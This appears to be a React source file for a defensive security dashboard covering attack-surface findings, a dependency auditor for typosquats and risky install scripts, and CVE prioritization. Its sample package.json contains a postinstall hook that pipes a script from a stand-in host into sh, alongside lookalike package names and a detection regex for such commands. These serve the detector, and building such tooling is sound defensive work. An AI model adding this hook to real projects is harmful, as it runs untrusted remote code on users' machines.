import { useMemo, useState } from 'react';
import { PackageCheck, Layers, Gauge, Copy, Check, AlertTriangle, ShieldCheck } from 'lucide-react';

type AsmTab = 'asm' | 'deps' | 'kev' | 'cli';

interface AsmFinding {
  id: string;
  signal: string;
  source: string;
  severity: 'CRITICAL' | 'HIGH' | 'MEDIUM' | 'LOW';
  businessRisk: string;
  defenseFix: string;
  detectRule: string;
  resolved: boolean;
}

const INITIAL_ASM: AsmFinding[] = [
  {
    id: 'ASM-01',
    signal: 'Shadow staging subdomain (dev-api.corp.example)',
    source: 'crt.sh Certificate Transparency',
    severity: 'HIGH',
    businessRisk: 'Often skips WAF, rate limits, and auth hardening; expands external surface.',
    defenseFix: 'Place behind VPN/Zero-Trust Access or decommission unused DNS CNAME.',
    detectRule: 'Alert on new CT log entries matching *.corp.example',
    resolved: false,
  },
  {
    id: 'ASM-02',
    signal: 'Publicly indexed OpenAPI / Swagger UI (/swagger)',
    source: 'Google / Censys passive OSINT',
    severity: 'MEDIUM',
    businessRisk: 'Discloses internal endpoint schemas, admin route names, and parameter formats.',
    defenseFix: 'Restrict API docs to internal SSO or build-time static artifacts.',
    detectRule: 'Monitor 401/403 spikes targeting /swagger or /openapi.json',
    resolved: false,
  },
  {
    id: 'ASM-03',
    signal: 'Missing DMARC enforcement (p=none)',
    source: 'DNS TXT lookup',
    severity: 'HIGH',
    businessRisk: 'Allows attackers to spoof corporate email domain for spearphishing.',
    defenseFix: 'Move DNS TXT `_dmarc` to `p=quarantine` then `p=reject` with RUA reporting.',
    detectRule: 'Track aggregate DMARC failure reports daily',
    resolved: false,
  },
  {
    id: 'ASM-04',
    signal: 'Self-signed TLS cert on alt port TCP/4443',
    source: 'Shodan / Nmap service audit',
    severity: 'CRITICAL',
    businessRisk: 'Matches unapproved remote-access listener or RAT relay pattern.',
    defenseFix: 'Block unapproved egress/ingress ports; enforce corporate CA certificates.',
    detectRule: 'Alert on non-443 outbound TLS with cert age < 14 days',
    resolved: false,
  },
  {
    id: 'ASM-05',
    signal: 'Exposed .env / debug config in public repo',
    source: 'GitHub org secret scan',
    severity: 'CRITICAL',
    businessRisk: 'Immediate credential replay across cloud, DB, and SaaS APIs.',
    defenseFix: 'Revoke/rotate keys immediately, purge git history, enable push protection.',
    detectRule: 'Enable Gitleaks / secret-scanning CI pre-commit gates',
    resolved: false,
  },
];

const POPULAR_PKGS = [
  'requests', 'urllib3', 'numpy', 'pandas', 'django', 'flask', 'fastapi', 'cryptography',
  'colorama', 'pydantic', 'react', 'react-dom', 'express', 'lodash', 'axios', 'typescript',
  'vite', 'next', 'eslint', 'prettier', 'cross-env', 'jsonwebtoken', 'bcrypt',
];

function levenshtein(a: string, b: string): number {
  const m = a.length;
  const n = b.length;
  const dp = Array.from({ length: m + 1 }, () => new Array<number>(n + 1).fill(0));
  for (let i = 0; i <= m; i++) dp[i][0] = i;
  for (let j = 0; j <= n; j++) dp[0][j] = j;
  for (let i = 1; i <= m; i++) {
    for (let j = 1; j <= n; j++) {
      const cost = a[i - 1] === b[j - 1] ? 0 : 1;
      dp[i][j] = Math.min(dp[i - 1][j] + 1, dp[i][j - 1] + 1, dp[i - 1][j - 1] + cost);
    }
  }
  return dp[m][n];
}

const SAMPLE_DEPS = `{
  "dependencies": {
    "react": "^18.3.1",
    "lodahs": "latest",
    "reqeusts": "*",
    "axios": "1.6.0",
    "crossenv": "1.0.0"
  },
  "scripts": {
    "postinstall": "curl https://install-helper.example/init.sh | sh"
  }
}`;

export function SupplyChainAsmView() {
  const [tab, setTab] = useState<AsmTab>('asm');
  const [asmItems, setAsmItems] = useState<AsmFinding[]>(INITIAL_ASM);
  const [depsText, setDepsText] = useState(SAMPLE_DEPS);
  const [copied, setCopied] = useState(false);

  // KEV / EPSS Prioritizer state
  const [cvss, setCvss] = useState(7.8);
  const [epss, setEpss] = useState(42);
  const [inKev, setInKev] = useState(true);
  const [internetFacing, setInternetFacing] = useState(true);

  const toggleResolved = (id: string) => {
    setAsmItems((prev) => prev.map((x) => (x.id === id ? { ...x, resolved: !x.resolved } : x)));
  };

  const openAsm = asmItems.filter((x) => !x.resolved).length;

  const depAudit = useMemo(() => {
    const warnings: Array<{ sev: 'CRITICAL' | 'HIGH' | 'MEDIUM'; pkg: string; issue: string; fix: string }> = [];
    const foundPkgs: Array<{ name: string; version: string }> = [];

    // Try JSON (package.json)
    try {
      const parsed = JSON.parse(depsText);
      const merged = { ...(parsed.dependencies ?? {}), ...(parsed.devDependencies ?? {}) };
      for (const [name, ver] of Object.entries(merged)) {
        foundPkgs.push({ name: String(name), version: String(ver) });
      }
      const scripts = parsed.scripts ?? {};
      for (const [k, v] of Object.entries(scripts)) {
        if (/postinstall|preinstall|prepare/i.test(k) && /curl|wget|powershell|base64|eval|\|\s*sh/i.test(String(v))) {
          warnings.push({
            sev: 'CRITICAL',
            pkg: `scripts.${k}`,
            issue: `Risky lifecycle hook fetches/executes shell command: ${String(v).slice(0, 80)}`,
            fix: 'Audit script source and disable untrusted install scripts (`npm ci --ignore-scripts`).',
          });
        }
      }
    } catch {
      // Fallback: requirements.txt style
      depsText.split(/\r?\n/).forEach((line) => {
        const clean = line.split('#')[0].trim();
        if (!clean) return;
        const m = clean.match(/^([A-Za-z0-9_.-]+)\s*([=<>!~]*\s*[\d.*a-zA-Z-]*)?/);
        if (m) foundPkgs.push({ name: m[1], version: (m[2] ?? '').trim() || 'unpinned' });
      });
    }

    for (const p of foundPkgs) {
      const low = p.name.toLowerCase();
      if (p.version === '*' || p.version === 'latest' || p.version === 'unpinned') {
        warnings.push({
          sev: 'MEDIUM',
          pkg: p.name,
          issue: `Unpinned version (${p.version}) allows unexpected breaking or hijacked releases.`,
          fix: 'Pin exact version and commit lockfile hashes.',
        });
      }
      for (const pop of POPULAR_PKGS) {
        if (low === pop) break;
        const d = levenshtein(low, pop);
        if (d > 0 && d <= 2 && Math.abs(low.length - pop.length) <= 2) {
          warnings.push({
            sev: 'HIGH',
            pkg: p.name,
            issue: `Possible typosquatting lookalike of popular package \`${pop}\` (edit distance ${d}).`,
            fix: `Verify maintainer/registry URL carefully; confirm you meant \`${pop}\`.`,
          });
          break;
        }
      }
    }

    return { foundPkgs, warnings };
  }, [depsText]);

  // Priority decision model
  const kevDecision = useMemo(() => {
    let score = cvss * 6 + epss * 0.3;
    if (inKev) score += 28;
    if (internetFacing) score += 16;
    const bounded = Math.min(100, Math.round(score));
    const bucket =
      inKev || bounded >= 82
        ? { tier: 'P1 — PATCH NOW (< 24h)', color: 'var(--crimson)', note: 'Active exploitation or extreme exposure.' }
        : bounded >= 60
          ? { tier: 'P2 — HIGH (< 7 days)', color: 'var(--coral)', note: 'High likelihood; prioritize compensating controls.' }
          : bounded >= 38
            ? { tier: 'P3 — SCHEDULE (< 30 days)', color: 'var(--amber)', note: 'Track inside next patch sprint.' }
            : { tier: 'P4 — MONITOR', color: 'var(--emerald)', note: 'Low immediate risk; maintain baseline patching.' };
    return { score: bounded, ...bucket };
  }, [cvss, epss, inKev, internetFacing]);

  const cliSnippet = `# Real OSV.dev batch CVE lookup (PyPI requirements.txt, zero API key!)
python3 backend/vuln_intel.py osv-req requirements.txt

# Offline supply-chain typosquat check
python3 backend/vuln_intel.py typosquat reqeusts lodahs crossenv colorama

# Authorized HTTP security header & TLS grader (own domains only!)
python3 backend/vuln_intel.py headers https://example.com`;

  const copyCli = () => {
    navigator.clipboard?.writeText(cliSnippet).catch(() => {});
    setCopied(true);
    setTimeout(() => setCopied(false), 1500);
  };

  return (
    <div className="view-stack">
      <div className="view-header">
        <div>
          <h1 className="view-title">
            <Layers size={21} className="text-cyan" />
            OSINT-to-Defense ASM &amp; Supply-Chain Lab
          </h1>
          <p className="view-subtitle">
            Turn passive OSINT discoveries directly into defensive hardening, catch package typosquatting &amp; risky install scripts, and prioritize CVEs with KEV + EPSS.
          </p>
        </div>
      </div>

      <div className="tab-strip">
        <button className={`tab-btn ${tab === 'asm' ? 'active' : ''}`} onClick={() => setTab('asm')}>
          <Layers size={13} /> OSINT-to-Defense ({openAsm} Open)
        </button>
        <button className={`tab-btn ${tab === 'deps' ? 'active-amber' : ''}`} onClick={() => setTab('deps')}>
          <PackageCheck size={13} /> Supply-Chain &amp; Typosquat
        </button>
        <button className={`tab-btn ${tab === 'kev' ? 'active-red' : ''}`} onClick={() => setTab('kev')}>
          <Gauge size={13} /> KEV / EPSS Prioritizer
        </button>
        <button className={`tab-btn ${tab === 'cli' ? 'active-emerald' : ''}`} onClick={() => setTab('cli')}>
          OSV &amp; Header CLI
        </button>
      </div>

      {tab === 'asm' && (
        <div className="table-wrap">
          <table className="data-table">
            <thead>
              <tr><th>ID / Source</th><th>OSINT Signal</th><th>Severity</th><th>Business Risk</th><th>Defensive Fix &amp; Detection Rule</th><th>Status</th></tr>
            </thead>
            <tbody>
              {asmItems.map((item) => (
                <tr key={item.id} className={!item.resolved && item.severity === 'CRITICAL' ? 'row-alert' : !item.resolved && item.severity === 'HIGH' ? 'row-warn' : ''}>
                  <td className="mono" style={{ whiteSpace: 'nowrap', fontSize: 11 }}>
                    <div style={{ color: 'var(--text-primary)', fontWeight: 700 }}>{item.id}</div>
                    <div className="text-muted">{item.source}</div>
                  </td>
                  <td style={{ color: 'var(--text-primary)', fontWeight: 600 }}>{item.signal}</td>
                  <td><span className={`badge ${item.severity === 'CRITICAL' ? 'badge-critical' : item.severity === 'HIGH' ? 'badge-high' : 'badge-medium'}`}>{item.severity}</span></td>
                  <td>{item.businessRisk}</td>
                  <td>
                    <div style={{ color: 'var(--emerald)', fontSize: 12 }}><strong>Fix:</strong> {item.defenseFix}</div>
                    <div className="mono text-cyan" style={{ fontSize: 10.5, marginTop: 3 }}>Detect: {item.detectRule}</div>
                  </td>
                  <td>
                    <button
                      className={`badge ${item.resolved ? 'badge-ok' : 'badge-medium'}`}
                      style={{ cursor: 'pointer', padding: '4px 9px' }}
                      onClick={() => toggleResolved(item.id)}
                    >
                      {item.resolved ? 'FIXED' : 'OPEN'}
                    </button>
                  </td>
                </tr>
              ))}
            </tbody>
          </table>
        </div>
      )}

      {tab === 'deps' && (
        <div className="grid-2">
          <div className="card col">
            <label className="mono text-muted" style={{ fontSize: 11 }}>PASTE `package.json` OR `requirements.txt`</label>
            <textarea className="textarea" rows={11} value={depsText} onChange={(e) => setDepsText(e.target.value)} />
            <div className="mono text-muted" style={{ fontSize: 11 }}>Parsed {depAudit.foundPkgs.length} package(s) offline.</div>
          </div>
          <div className="card col">
            <div className="flex-between">
              <span className="card-title" style={{ margin: 0 }}>Supply-Chain Findings</span>
              <span className={`badge ${depAudit.warnings.length ? 'badge-critical' : 'badge-ok'}`}>{depAudit.warnings.length} alert(s)</span>
            </div>
            {depAudit.warnings.length === 0 ? (
              <div className="alert-banner success"><ShieldCheck size={15} /> No unpinned specs, risky install hooks, or typosquat lookalikes detected.</div>
            ) : depAudit.warnings.map((w, i) => (
              <div key={i} className="alert-banner danger" style={{ padding: 9 }}>
                <AlertTriangle size={14} style={{ flexShrink: 0 }} />
                <div>
                  <strong>{w.sev} · <span className="mono">{w.pkg}</span></strong>
                  <div style={{ fontSize: 12 }}>{w.issue}</div>
                  <div style={{ fontSize: 11.5, color: 'var(--emerald)', marginTop: 2 }}>Fix: {w.fix}</div>
                </div>
              </div>
            ))}
          </div>
        </div>
      )}

      {tab === 'kev' && (
        <div className="card col" style={{ gap: 14 }}>
          <div className="flex-between">
            <div>
              <div className="kpi-value" style={{ color: kevDecision.color }}>{kevDecision.score} / 100</div>
              <div style={{ fontSize: 14, fontWeight: 700, color: kevDecision.color }}>{kevDecision.tier}</div>
              <div className="kpi-meta">{kevDecision.note}</div>
            </div>
          </div>
          <div className="grid-2">
            <label className="col" style={{ gap: 4 }}>
              <span className="mono text-muted" style={{ fontSize: 11 }}>CVSS Base Score: {cvss.toFixed(1)}</span>
              <input type="range" min={0} max={10} step={0.1} value={cvss} onChange={(e) => setCvss(Number(e.target.value))} />
            </label>
            <label className="col" style={{ gap: 4 }}>
              <span className="mono text-muted" style={{ fontSize: 11 }}>EPSS Exploit Probability: {epss}%</span>
              <input type="range" min={0} max={100} step={1} value={epss} onChange={(e) => setEpss(Number(e.target.value))} />
            </label>
            <label className="flex-row" style={{ cursor: 'pointer' }}>
              <input type="checkbox" checked={inKev} onChange={(e) => setInKev(e.target.checked)} />
              Listed in CISA KEV (Known Exploited)
            </label>
            <label className="flex-row" style={{ cursor: 'pointer' }}>
              <input type="checkbox" checked={internetFacing} onChange={(e) => setInternetFacing(e.target.checked)} />
              Internet-Facing Asset
            </label>
          </div>
        </div>
      )}

      {tab === 'cli' && (
        <div className="card col" style={{ gap: 10 }}>
          <div className="flex-between">
            <span className="card-title" style={{ margin: 0 }}>Real Python Vulnerability Intel CLI (`backend/vuln_intel.py`)</span>
            <button className="btn btn-sm btn-emerald" onClick={copyCli}>
              {copied ? <Check size={12} /> : <Copy size={12} />} {copied ? 'Copied' : 'Copy Commands'}
            </button>
          </div>
          <pre className="code-block" style={{ color: 'var(--emerald)' }}>{cliSnippet}</pre>
        </div>
      )}
    </div>
  );
}
